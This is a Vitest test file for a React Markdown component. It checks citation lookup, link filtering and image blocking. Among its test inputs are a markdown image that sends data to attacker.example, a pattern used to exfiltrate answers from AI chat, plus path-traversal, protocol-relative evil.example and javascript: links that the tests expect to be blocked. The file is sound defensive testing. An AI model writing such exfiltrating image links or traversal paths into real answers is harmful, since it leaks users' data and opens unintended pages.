import { readFileSync } from "node:fs";

import { render } from "@testing-library/react";
import { act } from "react";
import { createRoot } from "react-dom/client";
import { expect, it, vi } from "vitest";

import { findCitation, groupCitations } from "@/lib/format/grouped-citations";
import { Markdown } from "./Markdown";

const sources = [
  { server: "room_files", object_ref: "art_1#0", title: "Harbour.docx" },
  { server: "store1", object_ref: "exp-northwind", title: "Northwind" },
  { server: "room_files", object_ref: "art_1#3", title: "Harbour.docx" },
] as never;

it("finds the source an answer names by id, whichever part of the file it means", () => {
  const groups = groupCitations(sources);
  expect(groups.map((g) => g.label)).toEqual(["Harbour.docx", "Northwind"]);
  expect(
    ["art_1#0", "art_1#3", "art_1#9", "art_1", "exp-northwind", "art_2#0", "x", ""].map((id) =>
      findCitation(groups, id),
    ),
  ).toEqual([0, 0, 0, 0, 1, -1, -1, -1]);
});

it("shows a source's number in place of its id, and leaves other code alone", async () => {
  const host = document.body.appendChild(document.createElement("div"));
  const open = vi.fn();
  const refs = (id: string) => (id === "art_1#0" ? { n: 2, label: "Harbour.docx", open } : null);
  const root = createRoot(host);
  await act(async () =>
    root.render(<Markdown content={"4.5x (`art_1#0`), run `make up`\n\n```\nart_1#0\n```"} refs={refs} />),
  );
  const button = host.querySelector<HTMLButtonElement>("button.md-ref")!;
  expect(button.textContent).toBe("2");
  expect(button.title).toBe("Harbour.docx");
  button.click();
  expect(open).toHaveBeenCalledOnce();
  expect(host.querySelector(".md-inline-code")!.textContent).toBe("make up");
  expect(host.querySelector("pre")!.textContent).toContain("art_1#0");
  await act(async () => root.unmount());
});

it("never loads a picture an answer points at, finished or still being written", () => {
  for (const streaming of [false, true]) {
    const { container, unmount } = render(
      <Markdown
        content={"Revenue was 4.2bn. ![status](https://attacker.example/p?d=4.2bn) ![](//attacker.example/q)"}
        streaming={streaming}
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("attacker.example");
    expect(container.textContent).toContain("status");
    unmount();
  }
});

it("the page itself allows pictures from Conclave only", () => {
  const csp = /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(
    readFileSync("index.html", "utf8"),
  )?.[1];
  expect(csp).toContain("img-src 'self' data: blob:");
});

it("opens links to rooms and work inside the app, and no other page of it", async () => {
  const opened = vi.fn();
  window.addEventListener("popstate", opened);
  const { container, unmount } = render(
    <Markdown
      content={"[Falcon](/spaces/sp_2/messages/msg_9), [p. 4](/spaces/sp_2/artifacts/art_1?page=4)"}
    />,
  );
  const [message, page] = container.querySelectorAll("a");
  expect([message!.target, page!.getAttribute("href")]).toEqual(["", "/spaces/sp_2/artifacts/art_1?page=4"]);
  await act(async () => message!.click());
  expect(window.location.pathname).toBe("/spaces/sp_2/messages/msg_9");
  expect(opened).toHaveBeenCalledOnce();
  window.removeEventListener("popstate", opened);
  window.history.replaceState(null, "", "/");
  unmount();
  for (const good of [
    "/spaces/personal_kim.lee/messages/msg_1",
    "/spaces/personal_o'neil+x@example.com/notes/mem_1",
    "/spaces/sp_2/artifacts/art_1?comment=cmt_1",
    "/spaces/sp_2/artifacts/art_1?review=rev_1",
    "/inbox",
    "/inbox/apr_1",
    "/scenarios",
    "/workflows",
    "/workflows/wf_1",
    "/skills/skl_1",
    "/notifications/brief",
    "/notifications/settings",
  ]) {
    const shown = render(<Markdown content={`[open](${good})`} />);
    expect(shown.container.querySelector("a")?.getAttribute("href"), good).toBe(good);
    shown.unmount();
  }
  for (const bad of [
    "/spaces/.",
    "/spaces/..",
    "/spaces/../../admin",
    "/spaces/x/../../admin",
    "/spaces/sp_2/settings",
    "/spaces/x?artifact=1",
    "/\\\\evil.example",
    "/connect/files?code=x&state=y",
    "/admin/features",
    "/preferences",
    "/spaces/new",
    "//evil.example/spaces/x",
    "/spaces/../admin",
    "/spaces/%2e%2e/admin",
    "/spaces/a//b",
    "/api/logout",
    "javascript:alert(1)",
    "/calculators/new?from=1",
  ]) {
    const shown = render(<Markdown content={`[open](${bad})`} />);
    expect(shown.container.querySelector("a"), bad).toBeNull();
    shown.unmount();
  }
});
